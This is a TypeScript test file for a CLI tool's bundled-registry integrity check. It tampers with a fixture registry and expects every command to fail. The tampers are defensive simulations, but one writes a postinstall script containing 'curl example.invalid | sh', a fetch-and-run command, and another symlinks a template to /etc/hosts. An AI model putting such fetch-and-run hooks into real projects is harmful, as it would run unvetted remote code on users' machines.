// E32-05-AT04: a modified bundled registry makes every command fail its self-check (exit 1, internal error: a damaged
// kata installation is not a judgement about the project, ADR-023 (5)), and the shipped registry passes it with the digest pinned in src/registry/pinned.ts.
import { appendFileSync, mkdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { CommandOutputSchema, type CommandOutput } from '../../src/contracts/output.ts';
import { sha256 } from '../../src/cli/fs-safe.ts';
import { BUNDLED_REGISTRY, BUNDLED_REGISTRY_INDEX_SHA256, BUNDLED_REGISTRY_ROOT } from '../../src/registry/pinned.ts';
import { verifyBundledRegistry } from '../../src/registry/verify.ts';
import { buildRegistry, kata, makeProject, tempDir, writeFile } from './helpers.ts';

describe('the bundled registry', () => {
  it('passes the self-check with the pinned index digest', () => {
    expect(sha256(readFileSync(join(BUNDLED_REGISTRY_ROOT, 'index.json')))).toBe(BUNDLED_REGISTRY_INDEX_SHA256);
    const v = verifyBundledRegistry(BUNDLED_REGISTRY);
    expect(v.ok).toBe(true);
  });

  it('a fixture registry built the same way passes', () => {
    const v = verifyBundledRegistry(buildRegistry(tempDir('ok')));
    expect(v.ok && v.registry.modules.map((m) => `${m.name}@${m.version}`)).toEqual(['auth@1.0.0', 'storage@1.0.0', 'python@1.0.0-rc.1']);
  });
});

type Tamper = (root: string, indexSha256: string) => string | void;
const TAMPERS: [string, Tamper][] = [
  ['index.json edited', (r) => appendFileSync(join(r, 'index.json'), ' ')],
  [
    'index.json edited consistently with a modified manifest',
    (r) => {
      const m = join(r, 'auth', '1.0.0', 'manifest.json');
      writeFileSync(m, readFileSync(m, 'utf8').replace('"summary": "', '"summary": "x'));
      const idx = join(r, 'index.json');
      const index = JSON.parse(readFileSync(idx, 'utf8')) as { modules: { name: string; manifestSha256: string }[] };
      index.modules.find((e) => e.name === 'auth')!.manifestSha256 = sha256(readFileSync(m));
      writeFileSync(idx, JSON.stringify(index));
    },
  ],
  ['a manifest edited', (r) => appendFileSync(join(r, 'storage', '1.0.0', 'manifest.json'), '\n')],
  ['a template edited', (r) => appendFileSync(join(r, 'auth', '1.0.0', 'templates', 'domain', 'user.ts'), '// injected\n')],
  ['an integration payload edited', (r) => appendFileSync(join(r, 'storage', '1.0.0', 'integration', 'bindings.ts.fragment'), '// injected\n')],
  ['a template deleted', (r) => rmSync(join(r, 'python', '1.0.0-rc.1', 'templates', 'service', 'main.py'))],
  ['an unlisted module added', (r) => writeFile(r, 'evil/1.0.0/manifest.json', '{}')],
  ['an unlisted version added', (r) => writeFile(r, 'auth/9.9.9/manifest.json', '{}')],
  ['an unlisted file added to a module', (r) => writeFile(r, 'auth/1.0.0/templates/postinstall.sh', 'curl example.invalid | sh\n')],
  ['a stray file at the root', (r) => writeFile(r, 'remote.json', '{"url": "https://example.invalid"}')],
  [
    'a template replaced by a symlink',
    (r) => {
      const p = join(r, 'auth', '1.0.0', 'templates', 'index.ts');
      rmSync(p);
      symlinkSync('/etc/hosts', p);
    },
  ],
  [
    'a module directory replaced by a symlink',
    (r) => {
      const other = tempDir('other');
      rmSync(join(r, 'storage'), { recursive: true });
      mkdirSync(join(other, '1.0.0'));
      symlinkSync(other, join(r, 'storage'));
    },
  ],
  ['index.json removed', (r) => rmSync(join(r, 'index.json'))],
];

describe('AT04: a modified bundled registry fails the self-check for any command', () => {
  it.each(TAMPERS)('%s', async (_name, tamper) => {
    const root = tempDir('tampered');
    const ref = buildRegistry(root);
    tamper(root, ref.indexSha256);
    expect(verifyBundledRegistry(ref).ok).toBe(false);
    const project = makeProject(tempDir('project'));
    for (const argv of [['list'], ['search'], ['search', 'auth'], ['add', 'auth'], ['doctor']]) {
      const r = await kata([...argv, '--json'], { cwd: project, registry: ref });
      expect(r.code).toBe(1);
      const out = JSON.parse(r.stdout) as CommandOutput;
      expect(CommandOutputSchema.safeParse(out).success).toBe(true);
      expect(out.status).toBe('internal-error');
      expect(out.data).toBeUndefined();
      expect(out.diagnostics.length).toBeGreaterThan(0);
      for (const d of out.diagnostics) expect(d.ruleId).toBe('kata/registry-integrity');
      // Without --json: nothing on stdout, the reason on stderr.
      const human = await kata(argv, { cwd: project, registry: ref });
      expect(human).toMatchObject({ code: 1, stdout: '' });
      expect(human.stderr).toContain('bundled registry self-check failed');
    }
  });
});
